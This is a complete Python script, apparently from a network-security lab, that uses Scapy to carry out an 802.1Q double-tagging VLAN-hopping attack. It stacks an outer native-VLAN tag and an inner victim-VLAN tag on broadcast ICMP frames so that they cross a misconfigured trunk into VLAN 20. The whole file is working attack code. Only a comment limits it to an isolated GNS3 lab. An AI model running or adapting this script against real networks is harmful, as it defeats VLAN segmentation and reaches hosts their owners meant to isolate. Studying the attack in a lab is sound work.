#!/usr/bin/env python3
# Double tagging 802.1Q - injection with Scapy (documented EXTENSION).
# FOR EXCLUSIVE USE in the isolated GNS3 lab.
#
# Requires a 2-switch topology with a trunk whose native VLAN = the attacker's
# access VLAN (see double_tagging.md). Run on Kali:
#     sudo python3 double_tag.py
#
# The valid test is NOT that the frame leaves tagged, but that the VICTIM on
# VLAN 20 RECEIVES it: capture the injected ICMP on the victim (or its port).

from scapy.all import Ether, Dot1Q, IP, ICMP, sendp

IFACE      = "eth0"            # attacker interface toward the lab
NATIVE_VLAN = 1               # OUTER tag = trunk native VLAN (misconfigured)
VICTIM_VLAN = 20              # INNER tag = victim VLAN
VICTIM_IP   = "10.0.20.11"    # victim host on VLAN 20
COUNT       = 5

def build():
    # Double tag: the first switch "strips" the outer (native) one; the inner
    # survives and the second switch delivers the frame in the victim's VLAN.
    return (Ether(dst="ff:ff:ff:ff:ff:ff") /
            Dot1Q(vlan=NATIVE_VLAN) /
            Dot1Q(vlan=VICTIM_VLAN) /
            IP(dst=VICTIM_IP) / ICMP())

if __name__ == "__main__":
    pkt = build()
    print(f"[*] Injecting {COUNT} double-tagged frames "
          f"(outer=VLAN{NATIVE_VLAN}, inner=VLAN{VICTIM_VLAN}) via {IFACE} toward {VICTIM_IP}")
    print("[*] Capture on the VICTIM to prove reception (one-way attack).")
    sendp(pkt, iface=IFACE, count=COUNT, verbose=True)
    print("[+] Done.")
